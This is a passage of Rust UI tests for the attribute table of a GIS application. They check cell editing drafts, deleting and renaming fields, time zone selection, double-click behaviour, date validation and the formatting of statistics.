                    target_tree: egui::accesskit::TreeId::ROOT,
                    target_node: egui::Id::unique(("table_cell", ViewKey::Table(id), fid, 0usize)).accesskit_id(),
                    data: Some(egui::accesskit::ActionData::Value("old".into())),
                }));
                h.run_steps(2);
            }
            if by == "none" {
                // Keys that remove nothing type nothing.
                for key in [egui::Key::End, egui::Key::Delete, egui::Key::Home, egui::Key::Backspace] {
                    h.key_press(key);
                    h.run_steps(2);
                }
            }
            h.key_press(egui::Key::Enter);
            h.run_steps(4);
            let data = &h.state().session.project.tables[0].dataset;
            assert_eq!(data.value(0, 0).to_string(), if by == "none" { "saved" } else { "old" }, "by={by}");
        }
    }

    /// Schema changes and tool replacements discard a focused draft, but ordinary edits keep it.
    #[test]
    fn a_cell_draft_cannot_write_replaced_data() {
        for change in ["schema", "replacement", "edit"] {
            let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
            let added =
                app.run("layer.addDataText", json!({"fileName": "draft.csv", "text": "gone,edited,victim\nA,B,C\nD,E,F\n"})).unwrap();
            app.run("edit.enable", json!({"on": true})).unwrap();
            let id = added["id"].as_u64().unwrap() as u32;
            app.session.table_standalone = Some(id);
            let fields = app.session.project.tables[0].dataset.fields.clone();
            let fid = app.session.project.tables[0].dataset.features[0].id;
            let table_instance = Some(app.session.project.tables[0].instance_id());
            let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
                |ui, app: &mut RustGisApp| {
                    let ctx = ui.ctx().clone();
                    app.logic(&ctx);
                    app.ui(ui);
                },
                app,
            );
            h.run_steps(4);
            h.state_mut().table.editing = Some(CellEdit::new(ViewKey::Table(id), fid, 1, "B".into(), &fields, table_instance));
            h.run_steps(2);
            h.event(egui::Event::Text(" draft".into()));
            h.run_steps(2);
            match change {
                "schema" => {
                    h.state_mut().session.run("edit.deleteField", &json!({"table": id, "field": "gone"})).unwrap();
                }
                "replacement" => {
                    let mut data = h.state().session.project.table(id).unwrap().dataset.clone();
                    data.features.set_value(0, 1, V::Text("replacement".into()));
                    assert_eq!(h.state_mut().session.project.put_table(data), id);
                }
                _ => {
                    h.state_mut()
                        .session
                        .run("edit.setValue", &json!({"table": id, "row": 1, "field": "edited", "value": "ordinary edit"}))
                        .unwrap();
                }
            }
            h.key_press(egui::Key::Enter);
            h.run_steps(4);
            let data = &h.state().session.project.tables[0].dataset;
            assert_eq!(data.value(0, data.field_index("victim").unwrap()).to_string(), "C");
            assert_eq!(
                data.value(0, data.field_index("edited").unwrap()).to_string(),
                match change {
                    "replacement" => "replacement",
                    "edit" => "B draft",
                    _ => "B",
                }
            );
            assert!(h.state().table.editing.is_none());
        }
    }

    /// Deleting through the menu clears sorting when the schema lands, including a sort picked
    /// while the desktop worker is pending. Rendering alone deliberately does not land the job.
    #[test]
    fn deleting_a_field_from_its_menu_clears_the_sort() {
        for background in [false, true] {
            let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
            let added = app
                .run("layer.addDataText", json!({"fileName": "columns.csv", "text": "alpha,beta,gamma,delta\n1,8,3,4\n2,7,4,5\n"}))
                .unwrap();
            app.session.table_standalone = Some(added["id"].as_u64().unwrap() as u32);
            app.reads_off_frame = background;
            let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
                |ui, app: &mut RustGisApp| {
                    app.logic(&ui.ctx().clone());
                    show(app, ui);
                },
                app,
            );
            h.run_steps(4);
            h.state_mut().table.sort = vec![(2, true)];
            h.run_steps(2);
            h.get_by_label("alpha").click_secondary();
            h.run_steps(2);
            h.get_by_label("Delete Field").click();
            h.run_steps(4);
            if background {
                assert!(h.state().session.project.tables[0].dataset.field_index("alpha").is_some());
                assert_eq!(h.state().table.sort, [(2, true)], "queuing is not a schema change");
                h.state_mut().table.sort = vec![(2, false)];
                h.run_steps(2);
                let end = std::time::Instant::now() + std::time::Duration::from_secs(60);
                while crate::readjob::showing(h.state()) {
                    assert!(std::time::Instant::now() < end);
                    crate::readjob::land(h.state_mut());
                    std::thread::sleep(std::time::Duration::from_millis(1)); // test-wait: legacy polling for field deletion completion
                }
                h.run_steps(2);
            }
            assert!(h.state().session.project.tables[0].dataset.field_index("alpha").is_none());
            assert!(h.state().table.sort.is_empty(), "the old index would now sort by delta instead of gamma");
        }
    }

    /// Delete Field in a layer's column menu deletes from the layer whose table is open, not the
    /// one selected in Layers, with editing off, in one step to undo.
    #[test]
    fn deleting_a_field_from_a_layers_column_menu() {
        use rustgis_engine::data::{Geometry, GeometryType};
        use rustgis_engine::geom::Coord;
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let points = |name: &str| {
            let mut ds = Dataset::new(name, GeometryType::Point, fields(&["alpha", "beta"]));
            ds.push(Some(Geometry::Point(Coord::new(1.0, 2.0))), vec![V::Text("a".into()), V::Text("b".into())]);
            ds
        };
        let id = app.session.map_mut().add_dataset(points("Places"));
        let other = app.session.map_mut().add_dataset(points("Other"));
        app.session.table_layer = Some(id);
        app.session.active_layer = Some(other);
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(4);
        let names = |app: &RustGisApp, layer: u32| -> Vec<String> {
            app.session.map().layer(layer).unwrap().dataset.fields.iter().map(|f| f.name.clone()).collect()
        };
        let before = h.state().session.undo_depth();
        let mark = h.state().session.notice_mark();
        h.get_by_label("alpha").click_secondary();
        h.run_steps(2);
        h.get_by_label("Delete Field").click();
        h.run_steps(4);
        assert_eq!(names(h.state(), id), ["beta"]);
        assert_eq!(names(h.state(), other), ["alpha", "beta"]);
        assert!(h.state().session.notices_since(mark).is_empty(), "nothing used the field, so nothing is said");
        assert_eq!(h.state().session.undo_depth(), before + 1);
        assert_eq!(h.state().session.registry.get("edit.deleteField").map(|c| c.location), Some("Attribute Table"));
        h.state_mut().run("edit.undo", json!({})).unwrap();
        assert_eq!(names(h.state(), id), ["alpha", "beta"]);

        // A definition query that reads the field: it stays, and the refusal is said.
        h.state_mut().session.map_mut().layer_mut(id).unwrap().definition_query = Some("alpha = 'a'".into());
        h.run_steps(2);
        let before = h.state().session.undo_depth();
        let mark = h.state().session.notice_mark();
        h.get_by_label("alpha").click_secondary();
        h.run_steps(2);
        h.get_by_label("Delete Field").click();
        h.run_steps(4);
        assert_eq!(names(h.state(), id), ["alpha", "beta"]);
        assert_eq!(h.state().session.undo_depth(), before);
        let said = h.state().session.notices_since(mark);
        assert!(
            said.iter().any(|n| n.error && n.text.contains("the definition query (alpha = 'a') uses 'alpha': change or clear it first")),
            "{:?}",
            said.iter().map(|n| &n.text).collect::<Vec<_>>()
        );
    }

    /// A layer's Delete Field is greyed, saying why, on a column an earlier one shadows but for
    /// case and on a layer read in place from its file.
    #[cfg(not(target_arch = "wasm32"))]
    #[test]
    fn a_layers_delete_field_is_greyed_where_it_cant_delete() {
        use egui_kittest::kittest::NodeT;
        use rustgis_engine::data::{Geometry, GeometryType, raster::Crs, source::gpkg};
        use rustgis_engine::geom::Coord;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("places.gpkg");
        let points = |names: &[&str]| {
            let mut ds = Dataset::new("places", GeometryType::Point, fields(names));
            ds.push(Some(Geometry::Point(Coord::new(1.0, 2.0))), names.iter().map(|_| V::Text("a".into())).collect());
            ds
        };
        gpkg::write_in(&points(&["kind"]), &path, Crs::LonLat).unwrap();
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let twins = app.session.map_mut().add_dataset(points(&["Name", "name"]));
        let added = app.run("layer.addData", json!({"path": path, "stream": true})).unwrap();
        let streamed = added["layer"].as_u64().unwrap() as u32;
        assert!(app.session.map().layer(streamed).unwrap().is_streamed());
        app.session.table_layer = Some(twins);
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        for (layer, column, why) in [
            (twins, "Name", None),
            (twins, "name", Some(shadowed())),
            (streamed, "kind", Some("Load All Features before deleting a field.")),
        ] {
            h.state_mut().session.table_layer = Some(layer);
            h.run_steps(4);
            h.get_by_label(column).click_secondary();
            h.run_steps(2);
            let button = h.get_by_label("Delete Field");
            assert_eq!(button.accesskit_node().is_disabled(), why.is_some(), "{column}");
            if let Some(why) = why {
                button.hover();
                h.run_steps(4);
                assert!(h.query_by_label(why).is_some(), "{column}: {why}");
            }
            h.key_press(egui::Key::Escape);
            h.run_steps(2);
            assert!(h.query_by_label("Delete Field").is_none(), "the menu closed");
        }
    }

    /// Time Zone in a date-time column's menu finds a zone by typing and sets it on a standalone
    /// table's field, an undo step; other columns have no such row.
    #[test]
    fn a_date_time_columns_menu_sets_its_time_zone() {
        use rustgis_engine::data::{Field, FieldType, GeometryType, Zone};
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let mut ds =
            Dataset::new("log", GeometryType::None, vec![Field::new("seen", FieldType::DateTime), Field::new("day", FieldType::Date)]);
        ds.push(None, vec![V::parse("2026-03-05T14:30:00", FieldType::DateTime), V::Null]);
        app.session.table_standalone = Some(app.session.project.add_table(ds));
        let steps = app.session.undo_depth();
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(4);
        h.get_by_label("day").click_secondary();
        h.run_steps(2);
        h.get_by_label("Rename Column…");
        assert!(h.query_by_label_contains("Time Zone").is_none(), "a date has no time to place");
        h.key_press(egui::Key::Escape);
        h.run_steps(2);
        h.get_by_label("seen").click_secondary();
        h.run_steps(2);
        h.get_by_label_contains("Time Zone").click();
        h.run_steps(4);
        h.get_by_role_and_label(egui::accesskit::Role::TextInput, "Search").click();
        h.run_steps(2);
        h.event(egui::Event::Text("new york".into()));
        h.run_steps(4);
        assert!(h.query_by_label("Asia/Tokyo").is_none(), "filtered out");
        h.get_by_label("America/New_York").click();
        let end = std::time::Instant::now() + std::time::Duration::from_secs(60);
        h.run_steps(2);
        while crate::readjob::under_way(h.state()).is_some() {
            assert!(std::time::Instant::now() < end, "the time zone never landed");
            std::thread::sleep(std::time::Duration::from_millis(5)); // test-wait: the worker's completion is delivered by a real frame
            h.run_steps(1);
        }
        assert_eq!(h.state().session.project.tables[0].dataset.fields[0].zone, Zone::find("America/New_York"));
        assert_eq!(h.state().session.undo_depth(), steps + 1);
    }

    /// Rename Column… in a header's menu opens its name for typing: Enter shows the column by the
    /// new name, the field and the sort by it kept; Undo shows the field's name again; Escape and
    /// a rename left as it was change nothing and leave no Undo step.
    #[test]
    fn renaming_a_column_from_its_menu() {
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let added = app.run("layer.addDataText", json!({"fileName": "columns.csv", "text": "alpha,beta\n1,8\n2,7\n"})).unwrap();
        app.session.table_standalone = Some(added["id"].as_u64().unwrap() as u32);
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        let field = |h: &egui_kittest::Harness<RustGisApp>| h.state().session.project.tables[0].dataset.fields[0].clone();
        let undo_steps = |h: &egui_kittest::Harness<RustGisApp>| h.state().session.undo_depth();
        h.run_steps(4);
        h.state_mut().table.sort = vec![(0, false)];
        h.run_steps(2);
        let before = undo_steps(&h);

        // Escape: typed, then left as it was.
        h.get_by_label("alpha ↓").click_secondary();
        h.run_steps(2);
        h.get_by_label("Rename Column…").click();
        h.run_steps(2);
        assert!(h.state().table.renaming.is_some(), "the header opened for typing");
        h.event(egui::Event::Text("Nope".into()));
        h.run_steps(2);
        h.key_press(egui::Key::Escape);
        h.run_steps(2);
        assert!(h.state().table.renaming.is_none());
        assert_eq!(field(&h).alias, None);
        // Kept as it was: nothing runs.
        h.get_by_label("alpha ↓").click_secondary();
        h.run_steps(2);
        h.get_by_label("Rename Column…").click();
        h.run_steps(2);
        h.key_press(egui::Key::Enter);
        h.run_steps(2);
        assert_eq!(field(&h).alias, None);
        assert_eq!(undo_steps(&h), before, "no Undo step for a rename that changed nothing");

        // Typing replaces the name, which was selected; Enter keeps it.
        h.get_by_label("alpha ↓").click_secondary();
        h.run_steps(2);
        h.get_by_label("Rename Column…").click();
        h.run_steps(2);
        h.event(egui::Event::Text("Alpha count".into()));
        h.run_steps(2);
        h.key_press(egui::Key::Enter);
        h.run_steps(2);
        assert!(h.state().table.renaming.is_none());
        assert_eq!((field(&h).name.as_str(), field(&h).alias.as_deref()), ("alpha", Some("Alpha count")));
        assert_eq!(h.state().table.sort, [(0, false)], "still sorted by the renamed column");
        h.get_by_label("Alpha count ↓");

        // Undo shows the field's name again.
        h.state_mut().run("edit.undo", json!({})).unwrap();
        h.run_steps(2);
        assert_eq!(field(&h).alias, None);
        h.get_by_label("alpha ↓");

        // A value being typed in a cell stays through a rename (a script's, Undo's): the column
        // is the same field. A field added after it is another schema, and the draft goes.
        let table = h.state().session.project.tables[0].id;
        let (fid, schema, instance) = {
            let t = &h.state().session.project.tables[0];
            (t.dataset.features.row(0).unwrap().id(), t.dataset.fields.clone(), Some(t.instance_id()))
        };
        h.state_mut().table.editing = Some(CellEdit::new(ViewKey::Table(table), fid, 1, "draft".into(), &schema, instance));
        h.state_mut().run("edit.fieldAlias", json!({"table": table, "field": "beta", "alias": "Beta"})).unwrap();
        h.run_steps(2);
        assert_eq!(h.state().table.editing.as_ref().map(|e| e.text.as_str()), Some("draft"), "kept through a rename");
        h.state_mut().run("edit.addField", json!({"table": table, "name": "gamma", "type": "text"})).unwrap();
        h.run_steps(2);
        assert!(h.state().table.editing.is_none(), "dropped when the fields change");
        let before_close = undo_steps(&h);
        h.get_by_label("alpha").click_secondary();
        h.run_steps(2);
        h.get_by_label("Rename Column…").click();
        h.run_steps(2);
        h.event(egui::Event::Text("Kept on close".into()));
        h.run_steps(2);
        h.get_by_label("×").click();
        h.run_steps(2);
        assert_eq!(field(&h).alias.as_deref(), Some("Kept on close"), "Close commits like a click elsewhere");
        assert_eq!(undo_steps(&h), before_close + 1);
        assert!(h.state().session.table_standalone.is_none());
    }

    #[test]
    fn switching_tables_discards_a_column_rename() {
        for another_table in [false, true] {
            let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
            let first = app.run("layer.addDataText", json!({"fileName": "first.csv", "text": "alpha,beta\n1,8\n"})).unwrap();
            let second = app.run("layer.addDataText", json!({"fileName": "second.csv", "text": "gamma,delta\n2,7\n"})).unwrap();
            let first = first["id"].as_u64().unwrap() as u32;
            let second = second["id"].as_u64().unwrap() as u32;
            app.session.table_standalone = Some(first);
            let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
                |ui, app: &mut RustGisApp| {
                    app.logic(&ui.ctx().clone());
                    show(app, ui);
                },
                app,
            );
            h.run_steps(4);
            let before = h.state().session.undo_depth();
            h.get_by_label("alpha").click_secondary();
            h.run_steps(2);
            h.get_by_label("Rename Column…").click();
            h.run_steps(2);
            h.event(egui::Event::Text("Stale name".into()));
            h.run_steps(2);
            assert_eq!(h.state().table.renaming.as_ref().unwrap().text, "Stale name");
            h.state_mut().session.table_standalone = another_table.then_some(second);
            h.run_steps(2);
            assert!(h.state().table.renaming.is_none(), "a hidden rename must be discarded");
            h.state_mut().session.table_standalone = Some(first);
            h.run_steps(2);
            assert!(h.state().table.renaming.is_none(), "returning must not restore a rename draft");
            h.get_by_label("alpha");
            h.key_press(egui::Key::Enter);
            h.run_steps(2);
            assert_eq!(h.state().session.project.table(first).unwrap().dataset.fields[0].alias, None);
            assert_eq!(h.state().session.undo_depth(), before, "returning must not commit a stale rename");
        }
    }

    #[test]
    fn a_column_rename_belongs_to_its_table_instance() {
        for replaced in [true, false] {
            let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
            let added = app.run("layer.addDataText", json!({"fileName": "columns.csv", "text": "alpha,beta\n1,8\n"})).unwrap();
            let id = added["id"].as_u64().unwrap() as u32;
            app.session.table_standalone = Some(id);
            let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
                |ui, app: &mut RustGisApp| {
                    app.logic(&ui.ctx().clone());
                    show(app, ui);
                },
                app,
            );
            h.run_steps(4);
            h.get_by_label("alpha").click_secondary();
            h.run_steps(2);
            h.get_by_label("Rename Column…").click();
            h.run_steps(2);
            h.event(egui::Event::Text("Draft".into()));
            h.run_steps(2);
            assert_eq!(h.state().table.renaming.as_ref().unwrap().text, "Draft");
            if replaced {
                let data = h.state().session.project.table(id).unwrap().dataset.clone();
                assert_eq!(h.state_mut().session.project.put_table(data), id);
            } else {
                h.state_mut().run("edit.fieldAlias", json!({"table": id, "field": "beta", "alias": "Beta"})).unwrap();
            }
            let before = h.state().session.undo_depth();
            h.run_steps(2);
            assert_eq!(h.state().table.renaming.is_none(), replaced, "rename draft reached a replacement table");
            h.key_press(egui::Key::Enter);
            h.run_steps(2);
            assert_eq!(h.state().session.project.table(id).unwrap().dataset.fields[0].alias.as_deref(), (!replaced).then_some("Draft"));
            assert_eq!(h.state().session.undo_depth(), before + usize::from(!replaced));
        }
    }

    #[test]
    fn a_column_rename_does_not_follow_a_deleted_duplicate() {
        use rustgis_engine::data::{FieldType, GeometryType};
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let mut ds = Dataset::new("twins", GeometryType::None, vec![Field::new("alpha", FieldType::Integer); 2]);
        ds.push(None, vec![V::Int(1), V::Int(2)]);
        let id = app.session.project.add_table(ds);
        app.session.table_standalone = Some(id);
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(4);
        h.query_all_by_label("alpha").next().unwrap().click_secondary();
        h.run_steps(2);
        h.get_by_label("Rename Column…").click();
        h.run_steps(2);
        h.event(egui::Event::Text("Old draft".into()));
        h.run_steps(2);
        h.state_mut().session.run("edit.deleteField", &json!({"table": id, "field": "alpha"})).unwrap();
        let before = h.state().session.undo_depth();
        h.run_steps(2);
        assert!(h.state().table.renaming.is_none(), "schema changed under a column rename");
        h.key_press(egui::Key::Enter);
        h.run_steps(2);
        let table = h.state().session.project.table(id).unwrap();
        assert_eq!(table.dataset.fields.len(), 1);
        assert_eq!(table.dataset.fields[0].alias, None);
        assert_eq!(h.state().session.undo_depth(), before);
    }

    /// Typing into a cell of a reordered table, with a column hidden before it, writes the field
    /// shown there, not the one at that position in the dataset.
    #[test]
    fn a_cell_in_a_reordered_table_writes_its_own_field() {
        let mut app = RustGisApp::with_sample();
        // The table follows this project from here.
        prune_views(&mut app);
        let id = app.session.map().layers.first().map(|l| l.id).unwrap();
        app.session.table_layer = Some(id);
        let ds = &app.session.map().layer(id).unwrap().dataset;
        let text = |c: usize| (0..ds.features.len()).all(|r| matches!(ds.value(r, c), ValueRef::Text(_)));
        let col = (1..ds.fields.len()).find(|&c| text(c)).expect("a text field");
        let value = |app: &RustGisApp, c: usize| app.session.map().layer(id).unwrap().dataset.value(0, c).to_string();
        let before: Vec<String> = (0..ds.fields.len()).map(|c| value(&app, c)).collect();
        let fields = ds.fields.clone();
        // Hide field 0 and move `col` to the front.
        let mut v = TableView::default();
        v.hide(&fields, 0);
        while v.neighbour(&fields, col, true).is_some() {
            v.shift(&fields, col, true);
        }
        let shown = v.shown(&fields);
        assert_eq!(shown.first(), Some(&col));
        let instance = app.session.map().layer(id).map(|l| l.instance_id()).unwrap();
        app.table.views.insert(ViewKey::Layer(instance), v);
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                let ctx = ui.ctx().clone();
                app.logic(&ctx);
                app.ui(ui);
            },
            app,
        );
        h.run_steps(4);
        // Double-click the first row's cell in the first column shown: the editor opens on the
        // field drawn there, not the dataset's first.
        let cell = h
            .query_all_by_label(&before[col])
            .map(|n| n.rect())
            .min_by(|a, b| (a.min.y, a.min.x).partial_cmp(&(b.min.y, b.min.x)).unwrap_or(std::cmp::Ordering::Equal))
            .expect("the cell is drawn");
        h.event(egui::Event::PointerMoved(cell.center()));
        for _ in 0..2 {
            for pressed in [true, false] {
                h.event(egui::Event::PointerButton {
                    pos: cell.center(),
                    button: egui::PointerButton::Primary,
                    pressed,
                    modifiers: egui::Modifiers::default(),
                });
            }
        }
        h.run_steps(2);
        assert_eq!(h.state().table.editing.as_ref().map(|e| e.col), Some(col), "edits the field drawn there");
        h.event(egui::Event::Text("Zed".into()));
        h.run_steps(2);
        h.key_press(egui::Key::Enter);
        h.run_steps(2);
        for (c, was) in before.iter().enumerate() {
            let want = if c == col { format!("{was}Zed") } else { was.clone() };
            assert_eq!(value(h.state(), c), want, "field {c}");
        }
        // The view survives the frames, and the table drew only the shown columns.
        assert_eq!(h.state().table.views.get(&ViewKey::Layer(instance)).map(|v| v.shown(&fields)), Some(shown));
    }

    /// A double-click opens a cell's editor from anywhere in the cell, not only on its text.
    /// The Feature ID column is no field: a double-click there selects the row, nothing to edit.
    #[test]
    fn a_double_click_in_the_empty_part_of_a_cell_opens_its_editor() {
        let (app, id) = places();
        let mut h = window(app);
        let (col, value, oid) = {
            let ds = &h.state().session.map().layer(id).unwrap().dataset;
            let col = ds.field_index("Rank").expect("Rank is shown");
            (col, ds.value(0, col).to_string(), ds.features.row(0).unwrap().id())
        };
        // The first row's Rank text: the cell's empty space is right of it.
        let rank = h
            .query_all_by_label(&value)
            .map(|n| n.rect())
            .min_by(|a, b| (a.min.y, a.min.x).partial_cmp(&(b.min.y, b.min.x)).unwrap_or(std::cmp::Ordering::Equal))
            .expect("the cell is drawn");
        let empty = egui::pos2(rank.right() + 24.0, rank.center().y);
        let double_click = |h: &mut Window, at: egui::Pos2| {
            h.event(egui::Event::PointerMoved(at));
            for _ in 0..2 {
                for pressed in [true, false] {
                    h.event(egui::Event::PointerButton {
                        pos: at,
                        button: egui::PointerButton::Primary,
                        pressed,
                        modifiers: egui::Modifiers::default(),
                    });
                }
            }
            h.run_steps(2);
        };
        double_click(&mut h, empty);
        assert_eq!(
            h.state().table.editing.as_ref().map(|e| (e.fid, e.col)),
            Some((oid, col)),
            "a double-click in the empty part of the cell edits its field"
        );
        h.key_press(egui::Key::Escape);
        h.run_steps(2);
        assert!(h.state().table.editing.is_none(), "Escape leaves the editor");

        // The Feature ID column has no field to edit: its empty space opens no editor.
        let head = h.get_by_label("Feature ID").rect();
        double_click(&mut h, egui::pos2(head.center().x, rank.center().y));
        assert!(h.state().table.editing.is_none(), "the Feature ID column stays read-only");
    }

    /// With Selected only on, every row the table shows is already selected, so a plain
    /// click there picks nothing and the rows stay put. A double-click below the first row
    /// therefore reaches the cell and opens its editor with the selection intact (#5547).
    #[test]
    fn a_double_click_with_selected_only_on_opens_the_cell_and_keeps_the_selection() {
        let (app, id) = places();
        let mut h = window(app);
        let selected = |h: &Window| h.state().session.map().layer(id).unwrap().selection.clone();
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        h.get_by_label("Charlie").click_modifiers(egui::Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(&h), [0, 1, 2], "Alpha and the rows from it to Charlie");
        h.get_by_label("Selected only").click();
        h.run_steps(3);
        assert!(h.query_by_label("Delta").is_none(), "only the selected rows are shown");

        let (oid, col) = {
            let ds = &h.state().session.map().layer(id).unwrap().dataset;
            (ds.features.row(2).unwrap().id(), ds.field_index("Name").expect("Name is shown"))
        };
        let cell = h.get_by_label("Charlie").rect();
        let at = cell.center();
        let double_click = |h: &mut Window, at: egui::Pos2| {
            h.event(egui::Event::PointerMoved(at));
            for _ in 0..2 {
                for pressed in [true, false] {
                    h.event(egui::Event::PointerButton {
                        pos: at,
                        button: egui::PointerButton::Primary,
                        pressed,
                        modifiers: egui::Modifiers::default(),
                    });
                }
            }
            h.run_steps(2);
        };
        double_click(&mut h, at);
        assert_eq!(selected(&h), [0, 1, 2], "the rows being worked through stay selected");
        assert_eq!(
            h.state().table.editing.as_ref().map(|e| (e.fid, e.col)),
            Some((oid, col)),
            "a double-click on a row below the first opens its cell"
        );
        h.key_press(egui::Key::Escape);
        h.run_steps(2);
        assert!(h.state().table.editing.is_none(), "Escape leaves the editor");

        // Ctrl/Cmd-click still takes a row out of the selection, and out of the view.
        h.get_by_label("Bravo").click_modifiers(egui::Modifiers::COMMAND);
        h.run_steps(3);
        assert_eq!(selected(&h), [0, 2], "Ctrl-click takes Bravo out");
        assert!(h.query_by_label("Bravo").is_none(), "and out of the Selected only view");

        // A selected row a filter hides stays selected through a plain click on a shown one.
        h.state_mut().table.seed_filter_for_tests("Alpha");
        h.run_steps(3);
        assert!(h.query_by_label("Charlie").is_none(), "the filter hides Charlie, still selected");
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        assert_eq!(selected(&h), [0, 2], "the hidden selected row stays selected");
        h.state_mut().table.seed_filter_for_tests("");
        h.run_steps(2);
        assert!(h.query_by_label("Charlie").is_some(), "Charlie comes back with the filter cleared");
    }

    /// A date typed another way is refused with the form that works, which is then taken.
    #[test]
    fn a_refused_date_says_how_to_write_it() {
        use rustgis_engine::data::{Dataset, Field, FieldType, GeometryType};
        let mut ds = Dataset::new(
            "Visits",
            GeometryType::Point,
            vec![Field::new("visited", FieldType::Date), Field::new("seen", FieldType::DateTime), Field::new("n", FieldType::Integer)],
        );
        ds.push(None, vec![V::Null, V::Null, V::Null]);
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let id = app.session.map_mut().add_dataset(ds);
        app.run("edit.enable", json!({"on": true})).unwrap();
        app.session.table_layer = Some(id);
        let layer = app.session.map().layer(id).unwrap();
        let (key, schema) = (ViewKey::Layer(layer.instance_id()), layer.dataset.fields.clone());
        let fid = layer.dataset.features.iter().next().unwrap().id;
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                let ctx = ui.ctx().clone();
                app.logic(&ctx);
                app.ui(ui);
            },
            app,
        );
        h.run_steps(4);
        // Types `text` into column `col`: what the cell holds then, and what was said.
        let mut enter = |col: usize, text: &str| {
            let mark = h.state().session.notice_mark();
            h.state_mut().table.editing = Some(CellEdit::new(key, fid, col, String::new(), &schema, None));
            h.run_steps(2);
            h.event(egui::Event::Text(text.into()));
            h.run_steps(2);
            h.key_press(egui::Key::Enter);
            h.run_steps(2);
            let said: Vec<String> = h.state().session.notices_since(mark).iter().map(|n| n.text.clone()).collect();
            (h.state().session.map().layer(id).unwrap().dataset.value(0, col).to_string(), said.join(" "))
        };
        let null = V::Null.to_string();
        for (col, how, good) in [(0, "YYYY-MM-DD.", "2026-03-06"), (1, "YYYY-MM-DD HH:MM.", "2026-03-06 14:30")] {
            let (value, said) = enter(col, "3/6/2026");
            assert_eq!(value, null, "refused, not guessed");
            assert!(said.contains("“3/6/2026”") && said.contains(&format!("write it as {how}")), "{said}");
            let (value, said) = enter(col, good);
            assert_ne!(value, null, "{good} is taken");
            assert!(!said.contains("write it as"), "{said}");
        }
        // Another type is refused as before.
        let (_, said) = enter(2, "12a");
        assert!(said.contains("“12a” isn't a") && !said.contains("write it as"), "{said}");
    }

    #[test]
    fn typed_text_fits_its_field() {
        use rustgis_engine::data::FieldType as T;
        for (text, ty, ok) in [
            ("12", T::Integer, true),
            ("1.5", T::Double, true),
            ("12a", T::Integer, false),
            ("1e3", T::Integer, true),
            ("-7", T::Integer, true),
            ("1e30", T::Integer, false),
            ("1.5", T::Integer, false),
            ("9.21e18", T::Integer, true),
            ("1e19", T::Integer, false),
            ("NaN", T::Integer, false),
            ("inf", T::Double, false),
            ("tru", T::Boolean, false),
            ("No", T::Boolean, true),
            ("", T::Double, true),
            (" <null> ", T::Integer, true),
            ("anything", T::Text, true),
        ] {
            assert_eq!(fits(text, ty), ok, "{text:?} as {ty:?}");
        }
    }

    #[test]
    fn statistics_are_formatted_for_reading() {
        assert_eq!(fmt_stat(1234567.0), "1,234,567");
        assert_eq!(fmt_stat(-1234.5), "-1,234.5");
        assert_eq!(fmt_stat(0.25), "0.25");
        assert_eq!(fmt_stat(12.345678), "12.3457");
        assert_eq!(fmt_stat(12345.678), "12,345.68");
        assert_eq!(fmt_stat(0.0), "0");
        assert_eq!(fmt_stat(1e20), "1e20");
        let all = json!({"layer": "L", "field": "f", "selected": false, "rows": 1234});
        assert_eq!(stats_coverage(&all), "All 1,234 rows");
        let some = json!({"layer": "L", "field": "f", "selected": true, "rows": 12});
        assert_eq!(stats_coverage(&some), "The 12 selected rows");
        let kept = json!({"layer": "L", "field": "f", "selected": false, "rows": 1234, "hiddenByQuery": 2});
        assert_eq!(stats_coverage(&kept), "1,234 row(s) counted; 2 hidden by the definition query");
        let kept = json!({"layer": "L", "field": "f", "selected": true, "rows": 1, "hiddenByQuery": 1});
        assert_eq!(stats_coverage(&kept), "1 selected row(s) counted; 1 hidden by the definition query");
        let none = json!({"layer": "L", "field": "f", "selected": false, "rows": 4, "hiddenByQuery": 0});
